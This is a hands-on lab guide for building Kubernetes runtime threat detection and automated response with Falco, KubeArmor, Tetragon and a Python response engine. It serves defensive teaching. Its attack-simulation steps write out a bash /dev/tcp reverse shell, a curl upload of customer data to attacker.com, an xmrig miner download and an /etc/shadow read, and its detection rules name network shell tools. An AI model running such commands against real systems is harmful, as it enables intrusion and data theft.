# Project 03: Runtime Security & Automated Threat Detection System

## Project Overview

Build a comprehensive runtime security and threat detection system using KubeArmor, Falco, Tetragon, and automated incident response workflows to detect, alert, and remediate security threats in real-time.

## Scenario

You're implementing security operations for "SecureOps Inc", requiring:

- **Runtime threat detection**: Detect malicious behavior (crypto mining, reverse shells, data exfiltration)
- **Behavioral analysis**: Machine learning-based anomaly detection
- **Policy enforcement**: Block suspicious processes, file access, network connections
- **Automated response**: Quarantine pods, block IPs, alert SOC team
- **Forensics**: Capture evidence for investigation
- **Compliance**: Continuously monitor CIS Kubernetes Benchmark

## Duration

6-8 hours (can be split across multiple sessions)

## Prerequisites

- Completed Lab 03-05: KubeArmor
- Completed Lab 03-06: Falco
- Understanding of Linux syscalls, eBPF
- Knowledge of common attack techniques
- Prometheus/Grafana for monitoring

## Architecture

```
┌──────────────────────────────────────────────────────────────┐
│                      Attack Vectors                           │
│  Crypto Mining │ Reverse Shell │ Data Exfiltration │ Privesc │
└───────────────────────┬──────────────────────────────────────┘
                        │
                 Detection Layer
                        │
    ┌───────────────────┼────────────────────┐
    │                   │                    │
    ▼                   ▼                    ▼
┌─────────┐      ┌──────────┐       ┌───────────┐
│ Falco   │      │KubeArmor │       │ Tetragon  │
│         │      │          │       │           │
│ Syscall │      │ LSM/eBPF │       │ eBPF      │
│ Monitor │      │ Enforce  │       │ Process   │
│         │      │          │       │ Tracking  │
└────┬────┘      └─────┬────┘       └─────┬─────┘
     │                 │                   │
     │                 │                   │
     └─────────────────┼───────────────────┘
                       │
                       ▼
┌──────────────────────────────────────────────────────────────┐
│                 Event Processing Pipeline                     │
│                                                                │
│  ┌──────────┐      ┌───────────┐      ┌──────────────┐      │
│  │ Falco    │      │  Event    │      │  Correlation │      │
│  │ Sidekick │─────▶│  Router   │─────▶│    Engine    │      │
│  └──────────┘      └───────────┘      └──────────────┘      │
│                                                                │
│  Priority-based routing:                                      │
│  - CRITICAL: Immediate SOC alert + auto-block                 │
│  - WARNING: Aggregate + investigate                           │
│  - INFO: Log only                                              │
└──────────────────────┬───────────────────────────────────────┘
                       │
       ┌───────────────┼───────────────┬───────────────┐
       │               │               │               │
       ▼               ▼               ▼               ▼
┌───────────┐   ┌───────────┐   ┌──────────┐   ┌──────────┐
│  Slack    │   │PagerDuty  │   │  Loki    │   │  S3      │
│  Alerts   │   │ Incidents │   │  Logs    │   │ Evidence │
└───────────┘   └───────────┘   └──────────┘   └──────────┘
                       │
                       ▼
┌──────────────────────────────────────────────────────────────┐
│              Automated Response Actions                       │
│                                                                │
│  ┌────────────┐  ┌────────────┐  ┌────────────┐  ┌────────┐│
│  │ Quarantine │  │   Block    │  │  Capture   │  │ Scale  ││
│  │    Pod     │  │    IP      │  │  Evidence  │  │  Down  ││
│  └────────────┘  └────────────┘  └────────────┘  └────────┘│
└──────────────────────────────────────────────────────────────┘
                       │
                       ▼
┌──────────────────────────────────────────────────────────────┐
│            Security Operations Dashboard                      │
│                                                                │
│  Real-time threats │ Attack timeline │ Policy violations     │
│  Response actions  │ Forensic data   │ Compliance score      │
└──────────────────────────────────────────────────────────────┘
```

## Project Requirements

### Detection Coverage

1. **Process-Level Threats**
   - Crypto mining (xmrig, minerd)
   - Reverse shells (nc, bash -i)
   - Suspicious binaries (wget, curl in containers)
   - Privilege escalation attempts

2. **File-Level Threats**
   - Access to sensitive files (/etc/shadow, SSH keys)
   - Modification of system binaries
   - Data exfiltration (copying /data/* to external)

3. **Network-Level Threats**
   - Unexpected outbound connections
   - Connection to known malicious IPs
   - Lateral movement within cluster

4. **Container-Level Threats**
   - Privileged container creation
   - Host namespace access
   - Capability additions

### Response Capabilities

- **Automated**: Block process, kill pod, deny network
- **Semi-automated**: Alert + wait for approval
- **Manual**: Alert only, require investigation

## Implementation Steps

### Phase 1: Deploy Detection Stack (60 minutes)

#### Step 1: Deploy Falco with eBPF Driver

```bash
# Create monitoring namespace
kubectl create namespace security-monitoring

# Deploy Falco with custom rules
cat <<EOF > falco-values.yaml
driver:
  kind: ebpf  # Use modern eBPF driver
  
ebpf:
  path: /sys/fs/bpf
  
falco:
  rules_file:
    - /etc/falco/falco_rules.yaml
    - /etc/falco/falco_rules.local.yaml
    - /etc/falco/k8s_audit_rules.yaml
    - /etc/falco/rules.d
  
  json_output: true
  json_include_output_property: true
  json_include_tags_property: true
  
  priority: notice
  buffered_outputs: true
  
  outputs:
    rate: 1
    max_burst: 1000

  grpc:
    enabled: true
    bind_address: "0.0.0.0:5060"

falcosidekick:
  enabled: true
  webui:
    enabled: true
    redis:
      enabled: true
      
  config:
    slack:
      webhookurl: "${SLACK_WEBHOOK_URL}"
      minimumpriority: "warning"
      messageformat: "long"
    
    alertmanager:
      hostport: "http://alertmanager.monitoring:9093"
      minimumpriority: "warning"
    
    loki:
      hostport: "http://loki.monitoring:3100"
      minimumpriority: "debug"
    
    elasticsearch:
      hostport: "http://elasticsearch.monitoring:9200"
      index: "falco"
      type: "_doc"
      minimumpriority: "debug"
    
    webhook:
      address: "http://response-engine.security-monitoring:8080/webhook"
      minimumpriority: "critical"

customRules:
  crypto-mining.yaml: |-
    - rule: Detect Cryptocurrency Mining
      desc: Detects cryptocurrency mining processes
      condition: >
        spawned_process and (
          (proc.name in (xmrig, ethminer, minerd, ccminer, cgminer)) or
          (proc.cmdline contains "stratum+tcp") or
          (proc.cmdline contains "xmr-stak") or
          (proc.cmdline contains "cryptonight") or
          (proc.cmdline contains "nicehash")
        )
      output: >
        Cryptocurrency mining detected
        (user=%user.name command=%proc.cmdline
        container_id=%container.id container_name=%container.name
        image=%container.image.repository:%container.image.tag)
      priority: CRITICAL
      tags: [crypto, mining, malware]
      source: syscall
  
  reverse-shell.yaml: |-
    - rule: Reverse Shell Detected
      desc: Detects reverse shell connections
      condition: >
        spawned_process and (
          ((proc.name in (bash, sh, zsh, fish, dash)) and
           (proc.args contains "-i" or proc.args contains "/dev/tcp")) or
          ((proc.name in (nc, ncat, netcat)) and
           (proc.args contains "-e" or proc.args contains "-c"))
        )
      output: >
        Reverse shell detected
        (user=%user.name command=%proc.cmdline
        parent=%proc.pname connection=%fd.name
        container=%container.name image=%container.image.repository)
      priority: CRITICAL
      tags: [shell, reverse_shell, malware]
      source: syscall
  
  data-exfiltration.yaml: |-
    - macro: sensitive_data_dir
      condition: fd.name startswith /data or fd.name startswith /secrets
    
    - rule: Data Exfiltration via Network
      desc: Sensitive data being sent over network
      condition: >
        open_write and
        sensitive_data_dir and
        (proc.name in (curl, wget, nc, socat)) and
        fd.sip != "127.0.0.1"
      output: >
        Data exfiltration attempt detected
        (file=%fd.name process=%proc.name destination=%fd.sip:%fd.sport
        user=%user.name container=%container.name)
      priority: CRITICAL
      tags: [data_exfiltration, network]
      source: syscall
  
  suspicious-binaries.yaml: |-
    - list: allowed_dev_tools
      items: [git, npm, pip, go]
    
    - rule: Suspicious Binary Execution
      desc: Unexpected binary executed in production container
      condition: >
        spawned_process and
        container and
        k8s.ns.name != "kube-system" and
        (proc.name in (wget, curl, nc, nmap, tcpdump, strace)) and
        not proc.pname in (allowed_dev_tools)
      output: >
        Suspicious binary executed
        (binary=%proc.name command=%proc.cmdline
        parent=%proc.pname user=%user.name
        container=%container.name namespace=%k8s.ns.name)
      priority: WARNING
      tags: [suspicious, binary]
      source: syscall
  
  privilege-escalation.yaml: |-
    - rule: Privilege Escalation Attempt
      desc: Detect potential privilege escalation
      condition: >
        spawned_process and
        (proc.name in (sudo, su, passwd)) and
        (not user.name in (root))
      output: >
        Privilege escalation attempt
        (user=%user.name process=%proc.name command=%proc.cmdline
        container=%container.name)
      priority: CRITICAL
      tags: [privesc, escalation]
      source: syscall
  
  sensitive-file-access.yaml: |-
    - list: sensitive_files
      items: [/etc/shadow, /etc/sudoers, /root/.ssh, /home/*/.ssh/id_rsa]
    
    - rule: Sensitive File Access
      desc: Access to sensitive system files
      condition: >
        open_read and
        fd.name pmatch (sensitive_files)
      output: >
        Sensitive file accessed
        (file=%fd.name process=%proc.name user=%user.name
        container=%container.name)
      priority: WARNING
      tags: [file, sensitive]
      source: syscall

  container-escape.yaml: |-
    - rule: Container Escape Attempt
      desc: Detect container escape techniques
      condition: >
        spawned_process and
        (proc.cmdline contains "nsenter" or
         proc.cmdline contains "docker run --privileged" or
         fd.name startswith "/proc/self/ns")
      output: >
        Container escape attempt detected
        (command=%proc.cmdline user=%user.name container=%container.name)
      priority: CRITICAL
      tags: [container_escape, breakout]
      source: syscall

EOF

# Install Falco
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update

# Set Slack webhook (replace with your webhook)
export SLACK_WEBHOOK_URL="https://hooks.slack.com/services/YOUR/WEBHOOK/URL"

helm install falco falcosecurity/falco \
  -n security-monitoring \
  -f falco-values.yaml \
  --set "falcosidekick.config.slack.webhookurl=$SLACK_WEBHOOK_URL" \
  --wait

# Verify
kubectl get pods -n security-monitoring -l app.kubernetes.io/name=falco
kubectl get pods -n security-monitoring -l app.kubernetes.io/name=falcosidekick
```

#### Step 2: Deploy KubeArmor

```bash
# Deploy KubeArmor
curl -sfL https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/get | sudo sh -s -- -s
kubectl apply -f https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/k8s/kubearmor.yaml

# Wait for deployment
kubectl wait --for=condition=ready pod -l kubearmor-app=kubearmor -n kube-system --timeout=300s

# Install karmor CLI
curl -sfL https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/get | sudo sh -s -- -b /usr/local/bin -d install

# Verify
karmor probe
```

#### Step 3: Deploy Cilium Tetragon

```bash
# Add Helm repo
helm repo add cilium https://helm.cilium.io
helm repo update

# Install Tetragon
helm install tetragon cilium/tetragon \
  -n kube-system \
  --set tetragon.enabled=true \
  --set tetragon.grpc.enabled=true \
  --wait

# Verify
kubectl get pods -n kube-system -l app.kubernetes.io/name=tetragon
```

### Phase 2: Create Security Policies (90 minutes)

#### Step 4: KubeArmor Policies - Block Crypto Mining

```bash
cat <<EOF | kubectl apply -f -
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: block-crypto-mining
  namespace: default
spec:
  selector:
    matchLabels:
      app: production
  process:
    matchPaths:
    - path: /usr/bin/xmrig
      action: Block
    - path: /usr/local/bin/minerd
      action: Block
    - path: /usr/bin/ethminer
      action: Block
    matchPatterns:
    - pattern: /**/xmr-stak
      action: Block
    - pattern: /**/ccminer
      action: Block
  action: Block
---
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: block-network-miners
  namespace: default
spec:
  selector:
    matchLabels:
      app: production
  network:
    matchProtocols:
    - protocol: tcp
      fromSource:
      - path: /usr/bin/curl
      - path: /usr/bin/wget
      toPort: 3333  # Common Monero mining port
      action: Block
    - protocol: tcp
      toPort: 4444  # Another common mining port
      action: Block
    - protocol: tcp
      toPort: 5555
      action: Block
  action: Block
EOF
```

#### Step 5: KubeArmor Policies - Prevent Reverse Shells

```bash
cat <<EOF | kubectl apply -f -
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: block-reverse-shells
  namespace: default
spec:
  selector:
    matchLabels:
      app: production
  process:
    matchPaths:
    # Block interactive shells
    - path: /bin/sh
      fromSource:
      - path: /usr/bin/nc
      - path: /usr/bin/netcat
      action: Block
    - path: /bin/bash
      fromSource:
      - path: /usr/bin/nc
      - path: /usr/bin/netcat
      action: Block
    # Block socat
    - path: /usr/bin/socat
      action: Block
  action: Block
EOF
```

#### Step 6: KubeArmor Policies - Protect Sensitive Files

```bash
cat <<EOF | kubectl apply -f -
apiVersion: security.kubearmor.com/v1
kind: KubeArmorPolicy
metadata:
  name: protect-sensitive-files
  namespace: default
spec:
  selector:
    matchLabels:
      app: production
  file:
    matchPaths:
    # Block access to shadow file
    - path: /etc/shadow
      action: Block
    - path: /etc/sudoers
      action: Block
    # Block SSH key access
    matchDirectories:
    - dir: /root/.ssh/
      recursive: true
      action: Block
    - dir: /home/*/.ssh/
      recursive: true
      fromSource:
      - path: /usr/bin/curl
      - path: /usr/bin/wget
      - path: /usr/bin/nc
      action: Block
    # Audit sensitive data directory access
    - dir: /data/
      recursive: true
      action: Audit
  action: Audit
EOF
```

#### Step 7: Tetragon Tracing Policies

```bash
cat <<EOF | kubectl apply -f -
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: detect-exec-in-container
spec:
  kprobes:
  - call: "sys_execve"
    syscall: true
    args:
    - index: 0
      type: "string"
      sizeArgIndex: 3
    selectors:
    - matchArgs:
      - index: 0
        operator: "Equal"
        values:
        - "/bin/bash"
        - "/bin/sh"
      matchActions:
      - action: Post
---
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: detect-network-connections
spec:
  kprobes:
  - call: "tcp_connect"
    syscall: false
    return: true
    args:
    - index: 0
      type: "sock"
    selectors:
    - matchArgs:
      - index: 0
        operator: "Protocol"
        values:
        - "IPPROTO_TCP"
      matchActions:
      - action: Post
EOF
```

### Phase 3: Automate Incident Response (90 minutes)

#### Step 8: Deploy Response Engine

```bash
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: ServiceAccount
metadata:
  name: response-engine
  namespace: security-monitoring
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: response-engine
rules:
- apiGroups: [""]
  resources: ["pods", "pods/log"]
  verbs: ["get", "list", "delete"]
- apiGroups: [""]
  resources: ["namespaces"]
  verbs: ["get", "list"]
- apiGroups: ["apps"]
  resources: ["deployments", "statefulsets", "daemonsets"]
  verbs: ["get", "list", "patch"]
- apiGroups: ["networking.k8s.io"]
  resources: ["networkpolicies"]
  verbs: ["create", "patch", "delete"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: response-engine
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: response-engine
subjects:
- kind: ServiceAccount
  name: response-engine
  namespace: security-monitoring
---
apiVersion: v1
kind: ConfigMap
metadata:
  name: response-policies
  namespace: security-monitoring
data:
  policies.yaml: |
    policies:
      - name: "crypto_mining"
        condition:
          tags: ["crypto", "mining"]
          priority: "CRITICAL"
        actions:
          - type: "kill_pod"
            auto: true
          - type: "block_image"
            auto: true
          - type: "alert_soc"
            channel: "critical-alerts"
      
      - name: "reverse_shell"
        condition:
          tags: ["reverse_shell"]
          priority: "CRITICAL"
        actions:
          - type: "quarantine_pod"
            auto: true
          - type: "capture_evidence"
            auto: true
          - type: "alert_soc"
            channel: "critical-alerts"
      
      - name: "data_exfiltration"
        condition:
          tags: ["data_exfiltration"]
          priority: "CRITICAL"
        actions:
          - type: "block_network"
            auto: true
          - type: "preserve_pod"
            auto: true
          - type: "alert_soc"
            channel: "critical-alerts"
      
      - name: "suspicious_binary"
        condition:
          tags: ["suspicious"]
          priority: "WARNING"
        actions:
          - type: "log_event"
            auto: true
          - type: "alert_soc"
            channel: "investigations"
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: response-engine
  namespace: security-monitoring
spec:
  replicas: 2
  selector:
    matchLabels:
      app: response-engine
  template:
    metadata:
      labels:
        app: response-engine
    spec:
      serviceAccountName: response-engine
      containers:
      - name: engine
        image: python:3.11-slim
        command:
        - python
        - /app/response_engine.py
        ports:
        - containerPort: 8080
        volumeMounts:
        - name: app
          mountPath: /app
        - name: policies
          mountPath: /config
      volumes:
      - name: app
        configMap:
          name: response-engine-code
      - name: policies
        configMap:
          name: response-policies
---
apiVersion: v1
kind: Service
metadata:
  name: response-engine
  namespace: security-monitoring
spec:
  selector:
    app: response-engine
  ports:
  - port: 8080
    targetPort: 8080
EOF
```

#### Step 9: Response Engine Code

```bash
cat <<EOF | kubectl create configmap response-engine-code -n security-monitoring --from-file=/dev/stdin --dry-run=client -o yaml | kubectl apply -f -
apiVersion: v1
kind: ConfigMap
metadata:
  name: response-engine-code
  namespace: security-monitoring
data:
  response_engine.py: |
    #!/usr/bin/env python3
    import json
    import logging
    import yaml
    from http.server import HTTPServer, BaseHTTPRequestHandler
    from kubernetes import client, config
    
    logging.basicConfig(level=logging.INFO)
    logger = logging.getLogger(__name__)
    
    # Load Kubernetes config
    try:
        config.load_incluster_config()
    except:
        config.load_kube_config()
    
    v1 = client.CoreV1Api()
    apps_v1 = client.AppsV1Api()
    net_v1 = client.NetworkingV1Api()
    
    # Load response policies
    with open('/config/policies.yaml') as f:
        policies_config = yaml.safe_load(f)
        POLICIES = policies_config['policies']
    
    def match_policy(event):
        """Match event to response policy"""
        for policy in POLICIES:
            cond = policy['condition']
            
            # Check tags
            if 'tags' in cond:
                event_tags = event.get('tags', [])
                if not any(tag in event_tags for tag in cond['tags']):
                    continue
            
            # Check priority
            if 'priority' in cond:
                if event.get('priority') != cond['priority']:
                    continue
            
            logger.info(f"Matched policy: {policy['name']}")
            return policy
        
        return None
    
    def kill_pod(pod_name, namespace):
        """Terminate compromised pod"""
        try:
            v1.delete_namespaced_pod(pod_name, namespace)
            logger.info(f"Killed pod {namespace}/{pod_name}")
            return True
        except Exception as e:
            logger.error(f"Failed to kill pod: {e}")
            return False
    
    def quarantine_pod(pod_name, namespace):
        """Isolate pod with network policy"""
        policy = client.V1NetworkPolicy(
            metadata=client.V1ObjectMeta(
                name=f"quarantine-{pod_name}",
                namespace=namespace
            ),
            spec=client.V1NetworkPolicySpec(
                pod_selector=client.V1LabelSelector(
                    match_labels={"quarantined": "true"}
                ),
                policy_types=["Ingress", "Egress"],
                ingress=[],  # Deny all
                egress=[]    # Deny all
            )
        )
        
        try:
            # Label pod
            v1.patch_namespaced_pod(
                pod_name,
                namespace,
                {"metadata": {"labels": {"quarantined": "true"}}}
            )
            
            # Apply network policy
            net_v1.create_namespaced_network_policy(namespace, policy)
            logger.info(f"Quarantined pod {namespace}/{pod_name}")
            return True
        except Exception as e:
            logger.error(f"Failed to quarantine: {e}")
            return False
    
    def block_image(image):
        """Add image to block-list"""
        # In production, update admission controller
        logger.info(f"Blocked image: {image}")
        return True
    
    def capture_evidence(pod_name, namespace):
        """Capture logs and pod spec for forensics"""
        try:
            # Get logs
            logs = v1.read_namespaced_pod_log(pod_name, namespace)
            
            # Get pod spec
            pod = v1.read_namespaced_pod(pod_name, namespace)
            
            # Save to evidence store (S3, etc.)
            evidence = {
                "pod": pod.to_dict(),
                "logs": logs
            }
            
            logger.info(f"Captured evidence for {namespace}/{pod_name}")
            # In production: upload to S3
            return True
        except Exception as e:
            logger.error(f"Failed to capture evidence: {e}")
            return False
    
    def execute_actions(policy, event):
        """Execute response actions"""
        pod_name = event.get('output_fields', {}).get('container.name')
        namespace = event.get('output_fields', {}).get('k8s.ns.name', 'default')
        image = event.get('output_fields', {}).get('container.image.repository')
        
        results = []
        for action in policy['actions']:
            if not action.get('auto', False):
                logger.info(f"Skipping manual action: {action['type']}")
                continue
            
            action_type = action['type']
            
            if action_type == 'kill_pod':
                results.append(kill_pod(pod_name, namespace))
            elif action_type == 'quarantine_pod':
                results.append(quarantine_pod(pod_name, namespace))
            elif action_type == 'block_image':
                results.append(block_image(image))
            elif action_type == 'capture_evidence':
                results.append(capture_evidence(pod_name, namespace))
            elif action_type == 'log_event':
                logger.warning(f"Security event: {json.dumps(event)}")
                results.append(True)
        
        return all(results)
    
    class WebhookHandler(BaseHTTPRequestHandler):
        def do_POST(self):
            content_length = int(self.headers['Content-Length'])
            body = self.rfile.read(content_length)
            
            try:
                event = json.loads(body)
                logger.info(f"Received event: {event.get('rule', 'unknown')}")
                
                policy = match_policy(event)
                if policy:
                    success = execute_actions(policy, event)
                    status = 200 if success else 500
                else:
                    logger.info("No matching policy")
                    status = 200
                
                self.send_response(status)
                self.end_headers()
            except Exception as e:
                logger.error(f"Error processing event: {e}")
                self.send_response(500)
                self.end_headers()
    
    if __name__ == '__main__':
        server = HTTPServer(('0.0.0.0', 8080), WebhookHandler)
        logger.info("Response engine listening on port 8080")
        server.serve_forever()
EOF
```

### Phase 4: Deploy Test Workloads and Simulate Attacks (90 minutes)

#### Step 10: Deploy Vulnerable Application

```bash
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Namespace
metadata:
  name: sandbox
  labels:
    security: monitored
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: vulnerable-app
  namespace: sandbox
spec:
  replicas: 1
  selector:
    matchLabels:
      app: vulnerable-app
  template:
    metadata:
      labels:
        app: production  # Triggers KubeArmor policies
        app: vulnerable-app
    spec:
      containers:
      - name: app
        image: ubuntu:22.04
        command: ["/bin/sleep", "infinity"]
        securityContext:
          runAsUser: 0  # Run as root for testing
---
apiVersion: v1
kind: Service
metadata:
  name: vulnerable-app
  namespace: sandbox
spec:
  selector:
    app: vulnerable-app
  ports:
  - port: 80
    targetPort: 80
EOF

kubectl wait --for=condition=ready pod -l app=vulnerable-app -n sandbox --timeout=300s
```

#### Step 11: Simulate Crypto Mining Attack

```bash
# Get pod name
POD=$(kubectl get pod -n sandbox -l app=vulnerable-app -o jsonpath='{.items[0].metadata.name}')

# Install prerequisites
kubectl exec -n sandbox $POD -- apt-get update
kubectl exec -n sandbox $POD -- apt-get install -y wget

# Attempt to download crypto miner (will be blocked)
kubectl exec -n sandbox $POD -- wget -O /tmp/xmrig https://github.com/xmrig/xmrig/releases/download/v6.20.0/xmrig-6.20.0-linux-static-x64.tar.gz

# Try to execute (should be blocked by KubeArmor)
kubectl exec -n sandbox $POD -- /tmp/xmrig --help

# Check Falco alerts
kubectl logs -n security-monitoring -l app.kubernetes.io/name=falco --tail=50 | grep -i mining

# Check KubeArmor logs
karmor logs --namespace=sandbox --pod=$POD | grep -i block
```

#### Step 12: Simulate Reverse Shell Attack

```bash
# Install netcat
kubectl exec -n sandbox $POD -- apt-get install -y netcat

# Attempt reverse shell (will trigger Falco alert)
kubectl exec -n sandbox $POD -- bash -c "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" &

# Check alerts (should see CRITICAL alert + automated response)
kubectl logs -n security-monitoring -l app=response-engine --tail=50

# Verify pod quarantined or killed
kubectl get pods -n sandbox -l app=vulnerable-app
kubectl get networkpolicy -n sandbox
```

#### Step 13: Simulate Data Exfiltration

```bash
# Create sensitive data
kubectl exec -n sandbox $POD -- mkdir -p /data
kubectl exec -n sandbox $POD -- bash -c "echo 'sensitive customer data' > /data/customers.txt"

# Attempt exfiltration via curl (should trigger alert)
kubectl exec -n sandbox $POD -- curl -X POST -d @/data/customers.txt http://attacker.com/upload

# Check Falco alerts
kubectl logs -n security-monitoring -l app.kubernetes.io/name=falcosidekick --tail=20 | grep exfiltration
```

#### Step 14: Simulate Privilege Escalation

```bash
# Try to read shadow file (should be blocked)
kubectl exec -n sandbox $POD -- cat /etc/shadow

# Try to create new user (should alert)
kubectl exec -n sandbox $POD -- useradd -m attacker

# Check alerts
kubectl logs -n security-monitoring -l app.kubernetes.io/name=falco --tail=30 | grep -i privesc
```

### Phase 5: Forensics and Investigation (60 minutes)

#### Step 15: Deploy Forensics Tools

```bash
cat <<EOF | kubectl apply -f -
apiVersion: apps/v1
kind: Deployment
metadata:
  name: forensics-toolkit
  namespace: security-monitoring
spec:
  replicas: 1
  selector:
    matchLabels:
      app: forensics
  template:
    metadata:
      labels:
        app: forensics
    spec:
      serviceAccountName: response-engine
      containers:
      - name: toolkit
        image: ubuntu:22.04
        command: ["/bin/sleep", "infinity"]
        volumeMounts:
        - name: evidence
          mountPath: /evidence
      volumes:
      - name: evidence
        persistentVolumeClaim:
          claimName: forensics-evidence
---
apiVersion: v1
kind: PersistentVolumeClaim
metadata:
  name: forensics-evidence
  namespace: security-monitoring
spec:
  accessModes:
  - ReadWriteOnce
  resources:
    requests:
      storage: 10Gi
EOF
```

#### Step 16: Capture Pod Forensics

```bash
# Create forensics script
cat <<'EOF' > capture-forensics.sh
#!/bin/bash
POD_NAME=$1
NAMESPACE=$2
EVIDENCE_DIR="/evidence/${NAMESPACE}_${POD_NAME}_$(date +%Y%m%d_%H%M%S)"

mkdir -p $EVIDENCE_DIR

# Capture pod spec
kubectl get pod $POD_NAME -n $NAMESPACE -o yaml > $EVIDENCE_DIR/pod.yaml

# Capture logs
kubectl logs $POD_NAME -n $NAMESPACE --all-containers=true > $EVIDENCE_DIR/logs.txt

# Capture events
kubectl get events -n $NAMESPACE --field-selector involvedObject.name=$POD_NAME > $EVIDENCE_DIR/events.txt

# Capture process list (if pod still running)
kubectl exec -n $NAMESPACE $POD_NAME -- ps aux > $EVIDENCE_DIR/processes.txt 2>/dev/null || true

# Capture network connections
kubectl exec -n $NAMESPACE $POD_NAME -- netstat -tulpn > $EVIDENCE_DIR/network.txt 2>/dev/null || true

# Capture file system snapshot
kubectl exec -n $NAMESPACE $POD_NAME -- find / -type f -mtime -1 > $EVIDENCE_DIR/recent_files.txt 2>/dev/null || true

echo "Forensics captured in $EVIDENCE_DIR"
EOF

chmod +x capture-forensics.sh
./capture-forensics.sh vulnerable-app sandbox
```

### Phase 6: Monitoring Dashboard (60 minutes)

#### Step 17: Deploy Grafana Dashboard

```bash
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: ConfigMap
metadata:
  name: security-dashboard
  namespace: monitoring
  labels:
    grafana_dashboard: "1"
data:
  security-dashboard.json: |
    {
      "dashboard": {
        "title": "Security Operations Dashboard",
        "panels": [
          {
            "title": "Critical Alerts (Last 24h)",
            "targets": [{
              "expr": "count(falco_events{priority=\"Critical\"}) by (rule)"
            }],
            "type": "stat"
          },
          {
            "title": "Attack Timeline",
            "targets": [{
              "expr": "rate(falco_events_total[5m])"
            }],
            "type": "graph"
          },
          {
            "title": "Top Triggered Rules",
            "targets": [{
              "expr": "topk(10, count(falco_events_total) by (rule))"
            }],
            "type": "bargauge"
          },
          {
            "title": "Automated Responses",
            "targets": [{
              "expr": "sum(response_engine_actions_total) by (action_type)"
            }],
            "type": "piechart"
          },
          {
            "title": "KubeArmor Policy Violations",
            "targets": [{
              "expr": "rate(kubearmor_alerts_total[5m])"
            }],
            "type": "graph"
          }
        ]
      }
    }
EOF
```

### Phase 7: Compliance and Reporting (45 minutes)

#### Step 18: CIS Kubernetes Benchmark Scan

```bash
# Deploy kube-bench
kubectl apply -f https://raw.githubusercontent.com/aquasecurity/kube-bench/main/job.yaml

# Wait for completion
kubectl wait --for=condition=complete job/kube-bench --timeout=300s

# Get results
kubectl logs job/kube-bench | tee cis-benchmark-results.txt

# Parse critical failures
kubectl logs job/kube-bench | grep "\[FAIL\]"
```

#### Step 19: Generate Compliance Report

```bash
cat <<'EOF' > generate-compliance-report.sh
#!/bin/bash
REPORT_FILE="security-compliance-report-$(date +%Y%m%d).txt"

echo "Security Compliance Report - $(date)" > $REPORT_FILE
echo "======================================" >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "1. Runtime Security Coverage:" >> $REPORT_FILE
echo "   - Falco Rules: $(kubectl get -n security-monitoring cm falco -o jsonpath='{.data.falco_rules\.yaml}' | grep -c '^- rule:')" >> $REPORT_FILE
echo "   - KubeArmor Policies: $(kubectl get kubearm orpolicy --all-namespaces --no-headers | wc -l)" >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "2. Security Events (Last 24h):" >> $REPORT_FILE
# Query Loki for events
echo "   - Critical: TBD" >> $REPORT_FILE
echo "   - Warning: TBD" >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "3. Automated Response Actions:" >> $REPORT_FILE
kubectl logs -n security-monitoring -l app=response-engine --tail=1000 | grep -c "Killed pod" | xargs echo "   - Pods Terminated:" >> $REPORT_FILE
kubectl logs -n security-monitoring -l app=response-engine --tail=1000 | grep -c "Quarantined pod" | xargs echo "   - Pods Quarantined:" >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "4. CIS Benchmark Compliance:" >> $REPORT_FILE
kubectl logs job/kube-bench 2>/dev/null | grep "Total Score:" >> $REPORT_FILE || echo "   - Scan pending" >> $REPORT_FILE

echo "" >> $REPORT_FILE
echo "Report generated: $REPORT_FILE"
cat $REPORT_FILE
EOF

chmod +x generate-compliance-report.sh
./generate-compliance-report.sh
```

## Project Deliverables

### Required Artifacts

1. **Security Architecture Diagram**
2. **Detection Rules Documentation** (Falco, KubeArmor, Tetragon)
3. **Response Playbooks** - Automated and manual procedures
4. **Forensics Collection Procedures**
5. **Compliance Report** - CIS Benchmark results
6. **Attack Simulation Results** - Evidence of detection/response
7. **Grafana Security Dashboard**

### Validation Checklist

- [ ] Falco detecting all threat types
- [ ] KubeArmor blocking malicious processes
- [ ] Tetragon tracing system calls
- [ ] Response engine auto-remediating CRITICAL alerts
- [ ] Forensics captured for investigation
- [ ] Compliance report generated
- [ ] SOC alerts sent to Slack/PagerDuty
- [ ] Security dashboard displaying real-time threats

## Advanced Challenges

### Challenge 1: Machine Learning Anomaly Detection

Integrate anomaly detection:
- Train model on normal behavior
- Detect deviations (unusual syscalls, network patterns)
- Auto-tune Falco rules based on ML insights

### Challenge 2: Threat Intelligence Integration

Add threat intelligence feeds:
- Block known malicious IPs (abuse.ch, Spamhaus)
- Match file hashes against malware databases
- Enrich alerts with MITRE ATT&CK tactics

### Challenge 3: Container Sandboxing

Deploy gVisor or Kata Containers:
- Strong isolation for untrusted workloads
- Reduced attack surface
- Compare with standard runt time

### Challenge 4: Distributed Tracing for Attacks

Correlate multi-stage attacks:
- Track attack progression across pods
- Build attack graph visualization
- Identify patient zero

## Troubleshooting Guide

### Issue: Falco not detecting events

**Diagnosis**:
```bash
kubectl logs -n security-monitoring -l app.kubernetes.io/name=falco | grep ERROR
```

**Solution**: Check eBPF probe loaded, rules syntax, pod network access

### Issue: KubeArmor policy not blocking

**Diagnosis**:
```bash
karmor logs --namespace=<ns> --pod=<pod>
```

